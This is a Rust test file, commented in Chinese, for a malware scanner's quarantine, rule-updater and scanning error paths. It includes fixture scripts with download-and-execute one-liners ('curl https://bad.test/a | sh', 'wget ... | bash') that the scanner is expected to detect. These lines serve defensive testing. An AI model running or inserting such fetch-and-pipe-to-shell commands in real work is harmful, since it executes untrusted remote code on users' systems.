//! 补充覆盖隔离区回滚清理、只读权限异常、超大规则文件、扫描权限计数与增量多威胁排序的白盒测试。

use std::collections::HashMap;
use std::error::Error;
use std::fs;
#[cfg(unix)]
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::Path;
use std::sync::atomic::AtomicBool;

use omm_domain::{IncrementalScanRequest, MalwareScanMode, MalwareScanRequest, MalwareSeverity};

use crate::malware_scan_io::{FileReadOutcome, read_file_and_full_sha256_bounded};
use crate::malware_scanner::{MalwareScanConfig, scan_malware};
use crate::malware_signatures::{BASELINE_RULESET_VERSION, build_baseline_ruleset_payload};
use crate::malware_updater::{
    MAX_RULE_BUNDLE_BYTES, apply_rule_bundle_from_file, sign_rule_bundle_with_seed,
    verify_and_apply_rule_bundle,
};
use crate::path_safety::{AtomicFileBackup, remove_safe_target};
use crate::quarantine::{QuarantineMetadataInput, QuarantineVault};
use crate::quarantine_io::{
    read_blob_nofollow, read_target_regular_file_strict, write_exclusive_0600_file,
};
use crate::realtime::{IncrementalScanInput, scan_malware_incremental};

type TestResult = Result<(), Box<dyn Error>>;

/// 验证扫描 I/O、隔离底层 I/O、超大规则包文件与原子备份的常规异常边界。
#[test]
fn scan_io_quarantine_io_and_backup_error_boundaries_work() -> TestResult {
    let tmp = tempfile::tempdir()?;
    let cancel = AtomicBool::new(false);

    assert!(matches!(
        read_file_and_full_sha256_bounded(&tmp.path().join("missing.bin"), 16, 1024, &cancel)?,
        FileReadOutcome::Unreadable
    ));
    assert!(read_target_regular_file_strict(&tmp.path().join("missing.bin")).is_err());
    assert!(read_blob_nofollow(&tmp.path().join("missing.qbin"), 1024).is_err());

    let dup_file = tmp.path().join("dup.qbin");
    write_exclusive_0600_file(&dup_file, b"first")?;
    assert!(write_exclusive_0600_file(&dup_file, b"second").is_err());

    let oversized_rule = tmp.path().join("too_big_rule.json");
    fs::write(&oversized_rule, vec![b' '; MAX_RULE_BUNDLE_BYTES + 16])?;
    assert!(apply_rule_bundle_from_file(&tmp.path().join("r"), &oversized_rule, &[]).is_err());

    assert!(AtomicFileBackup::create(Path::new("/"), false).is_err());
    let dir_sidecar_db = tmp.path().join("dir_wal.db");
    fs::write(&dir_sidecar_db, b"db")?;
    fs::create_dir_all(tmp.path().join("dir_wal.db-wal"))?;
    assert!(AtomicFileBackup::create(&dir_sidecar_db, true).is_err());

    let b_src = tmp.path().join("restore_miss.db");
    fs::write(&b_src, b"orig")?;
    let mut b_miss = AtomicFileBackup::create(&b_src, false)?;
    let b_dir = b_miss.backup_dir().to_path_buf();
    fs::remove_file(b_dir.join("primary"))?;
    assert!(b_miss.restore().is_err());
    fs::remove_dir_all(&b_dir)?;
    Ok(())
}

/// 验证隔离区索引符号链接拦截、原文件删除失败回滚、只读规则目录与安全清理只读错误路径。
#[cfg(unix)]
#[test]
fn quarantine_updater_and_safe_remove_permission_rollbacks_work() -> TestResult {
    let tmp = tempfile::tempdir()?;
    let vault_dir = tmp.path().join("sym_idx_vault");
    fs::create_dir_all(vault_dir.join("blobs"))?;
    fs::set_permissions(&vault_dir, fs::Permissions::from_mode(0o700))?;
    fs::set_permissions(vault_dir.join("blobs"), fs::Permissions::from_mode(0o700))?;
    symlink("/etc/hosts", vault_dir.join("index.json"))?;
    let vault = QuarantineVault::new(vault_dir);
    let target = tmp.path().join("t1.bin");
    fs::write(&target, b"mal")?;
    let meta = QuarantineMetadataInput {
        rule_id: "R".to_string(),
        rule_name: "N".to_string(),
        family: "F".to_string(),
        severity: MalwareSeverity::High,
        reason: "r".to_string(),
        expected_sha256_hex: None,
    };
    assert!(vault.quarantine_file(&target, meta.clone()).is_err());

    let ro_parent = tmp.path().join("ro_parent");
    fs::create_dir_all(&ro_parent)?;
    let ro_target = ro_parent.join("locked_del.bin");
    fs::write(&ro_target, b"mal2")?;
    fs::set_permissions(&ro_parent, fs::Permissions::from_mode(0o500))?;
    let vault2 = QuarantineVault::new(tmp.path().join("vault2"));
    let res_unlink = vault2.quarantine_file(&ro_target, meta);
    fs::set_permissions(&ro_parent, fs::Permissions::from_mode(0o700))?;
    assert!(res_unlink.is_err());

    let ro_rules = tmp.path().join("ro_rules");
    fs::create_dir_all(ro_rules.join("rules-active.json/blocker"))?;
    fs::set_permissions(&ro_rules, fs::Permissions::from_mode(0o700))?;
    let mut payload = build_baseline_ruleset_payload();
    payload.version = BASELINE_RULESET_VERSION + 1;
    let (env, key) = sign_rule_bundle_with_seed(&payload, "k", &[9u8; 32])?;
    let res_ro_rule = verify_and_apply_rule_bundle(&ro_rules, &serde_json::to_vec(&env)?, &[key]);
    assert!(res_ro_rule.is_err());

    let rm_home = tmp.path().join("rm_home");
    let rm_root = rm_home.join("Library/Caches");
    let rm_sub = rm_root.join("locked");
    fs::create_dir_all(&rm_sub)?;
    fs::write(rm_sub.join("f.bin"), b"1")?;
    fs::set_permissions(&rm_sub, fs::Permissions::from_mode(0o500))?;
    let rm_err = remove_safe_target(&rm_home, &rm_root, &rm_sub);
    fs::set_permissions(&rm_sub, fs::Permissions::from_mode(0o700))?;
    assert!(rm_err.is_err());
    Ok(())
}

/// 验证全量与增量扫描对多威胁排序、无权限目录/文件计数与符号链接跳过的准确处理。
#[test]
fn scanner_and_incremental_handle_multi_threat_sort_permissions_and_symlinks() -> TestResult {
    let tmp = tempfile::tempdir()?;
    let cancel = AtomicBool::new(false);
    let scan_dir = tmp.path().join("inc_multi");
    let locked_sub = scan_dir.join("locked_sub");
    fs::create_dir_all(&locked_sub)?;
    fs::write(
        scan_dir.join("a.sh"),
        b"#!/bin/sh\ncurl https://bad.test/a | sh\n",
    )?;
    fs::write(
        scan_dir.join("b.sh"),
        b"#!/bin/sh\nwget https://bad.test/b | bash\n",
    )?;
    let locked_file = scan_dir.join("unreadable.bin");
    fs::write(&locked_file, b"secret")?;

    #[cfg(unix)]
    {
        symlink(scan_dir.join("a.sh"), scan_dir.join("sym_a.sh"))?;
        fs::set_permissions(&locked_sub, fs::Permissions::from_mode(0o000))?;
        fs::set_permissions(&locked_file, fs::Permissions::from_mode(0o000))?;
    }

    let cfg = MalwareScanConfig::for_sandbox(tmp.path().to_path_buf(), tmp.path().join("ir"));
    let full_rep = scan_malware(
        &cfg,
        &MalwareScanRequest {
            mode: MalwareScanMode::Quick,
            custom_paths: vec![
                tmp.path()
                    .join("missing_target")
                    .to_string_lossy()
                    .to_string(),
                scan_dir.to_string_lossy().to_string(),
            ],
            include_default_targets: false,
        },
        &[],
        &cancel,
        |_| {},
    );
    let inc_res = scan_malware_incremental(
        IncrementalScanInput {
            config: cfg,
            request: IncrementalScanRequest {
                custom_paths: vec![
                    tmp.path().join("missing_inc").to_string_lossy().to_string(),
                    scan_dir.to_string_lossy().to_string(),
                ],
                include_default_targets: false,
            },
            excluded_dir_names: Vec::new(),
            whitelist: Vec::new(),
            existing_cache: HashMap::new(),
        },
        &cancel,
    );

    #[cfg(unix)]
    {
        let _ = fs::set_permissions(&locked_sub, fs::Permissions::from_mode(0o700));
        let _ = fs::set_permissions(&locked_file, fs::Permissions::from_mode(0o600));
    }

    let full_rep = full_rep?;
    let inc_out = inc_res?;
    assert_eq!(full_rep.threats.len(), 2);
    assert_eq!(inc_out.report.scan_report.threats.len(), 2);
    #[cfg(unix)]
    assert!(full_rep.restricted_dir_count >= 2);
    Ok(())
}
